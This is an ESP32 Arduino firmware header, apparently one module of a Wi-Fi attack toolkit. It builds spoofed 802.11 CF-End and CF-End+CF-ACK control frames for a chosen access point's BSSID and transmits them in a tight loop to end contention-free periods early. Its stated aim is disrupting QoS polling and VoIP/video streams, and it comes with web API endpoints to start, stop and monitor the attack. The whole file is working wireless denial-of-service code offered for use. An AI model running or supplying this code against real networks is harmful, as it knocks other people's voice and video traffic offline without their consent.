#pragma once
// cf_end_inject.h — CF-End (Contention Free End) frame injection.
// Sends CF-End frames to prematurely terminate PCF/HCCA contention-free periods,
// disrupting QoS polling schedules and VoIP/video streams.
// Prefix: cfe_

#include <Arduino.h>
#include <WiFi.h>
#include <esp_wifi.h>
#include "frames.h"
#include "module.h"
#include "safety.h"

static bool cfe_running = false;
static TaskHandle_t cfe_task = nullptr;
static volatile uint32_t cfe_errors = 0;
static uint8_t cfe_bssid[6];
static uint8_t cfe_ch = 0;
static uint32_t cfe_sent = 0;

static String cfe_get(const String &q, const char *k) {
  int i = q.indexOf(String(k) + "=");
  if (i < 0)
    return "";
  i += strlen(k) + 1;
  int e = q.indexOf('&', i);
  return q.substring(i, e < 0 ? q.length() : e);
}

// CF-End: control frame, subtype 1110 (0xe4), 20 bytes
static size_t cfe_build(uint8_t *buf, const uint8_t *bssid) {
  uint8_t *p = buf;
  // Frame control: type=01 (control), subtype=1110 (CF-End)
  *p++ = 0xe4;
  *p++ = 0x00;
  // Duration = 0
  *p++ = 0x00;
  *p++ = 0x00;
  // RA: broadcast
  memset(p, 0xff, 6);
  p += 6;
  // BSSID
  memcpy(p, bssid, 6);
  p += 6;
  return (size_t)(p - buf);
}

// CF-End+CF-ACK: 0xf4
static size_t cfe_build_cfack(uint8_t *buf, const uint8_t *bssid) {
  uint8_t *p = buf;
  *p++ = 0xf4;
  *p++ = 0x00;
  *p++ = 0x00;
  *p++ = 0x00;
  memset(p, 0xff, 6);
  p += 6;
  memcpy(p, bssid, 6);
  p += 6;
  return (size_t)(p - buf);
}

static void cfe_run(void *) {
  uint8_t frame[20];
  cfe_errors = 0;
  while (cfe_running) {
    if (!safety_rate_ok(1)) {
      vTaskDelay(pdMS_TO_TICKS(50));
      continue;
    }
    size_t n = cfe_build(frame, cfe_bssid);
    esp_err_t err = esp_wifi_80211_tx(WIFI_IF_AP, frame, n, false);
    if (err == ESP_OK)
      cfe_sent++;
    else if (++cfe_errors == 1)
      Serial.printf("[cf_end] TX: %s\n", esp_err_to_name(err));
    n = cfe_build_cfack(frame, cfe_bssid);
    esp_wifi_80211_tx(WIFI_IF_AP, frame, n, false);
    cfe_sent++;
    vTaskDelay(pdMS_TO_TICKS(5));
  }
  cfe_task = nullptr;
  vTaskDelete(nullptr);
}

static bool cfe_start(const String &q) {
  String bs = cfe_get(q, "bssid");
  if (bs.length() != 17)
    return false;
  unsigned _b[6] = {0};
  if (sscanf(bs.c_str(), "%x:%x:%x:%x:%x:%x", &_b[0], &_b[1], &_b[2], &_b[3], &_b[4], &_b[5]) != 6)
    return false;
  for (int i = 0; i < 6; i++)
    cfe_bssid[i] = (uint8_t)_b[i];
  String ch = cfe_get(q, "ch");
  if (ch.length())
    cfe_ch = ch.toInt();
  if (cfe_ch)
    esp_wifi_set_channel(cfe_ch, WIFI_SECOND_CHAN_NONE);
  cfe_sent = 0;
  cfe_errors = 0;
  cfe_running = true;
  xTaskCreate(cfe_run, "cf_end_inject", 4096, nullptr, 5, &cfe_task);
  return true;
}

static void cfe_stop() {
  cfe_running = false;
}

static void cfe_routes() {
  extern WebServer server;
  server.on("/api/cf_end/start", HTTP_POST, []() {
    if (!auth_check()) {
      auth_reject();
      return;
    }
    String q;
    for (int i = 0; i < server.args(); i++) {
      if (i)
        q += '&';
      q += server.argName(i) + '=' + server.arg(i);
    }
    bool ok = tool_start("cf_end_inject", q);
    server.send(200, "application/json", ok ? "{\"ok\":1}" : "{\"ok\":0,\"err\":\"busy\"}");
  });
  server.on("/api/cf_end/stop", HTTP_POST, []() {
    if (!auth_check()) {
      auth_reject();
      return;
    }
    tool_stop("cf_end_inject");
    server.send(200, "application/json", "{\"ok\":1}");
  });
  server.on("/api/cf_end/status", HTTP_GET, []() {
    if (!auth_check()) {
      auth_reject();
      return;
    }
    server.send(200, "application/json",
                "{\"running\":" + String(cfe_running ? 1 : 0) + ",\"sent\":" + String(cfe_sent) +
                    ",\"errors\":" + String(cfe_errors) + "}");
  });
}
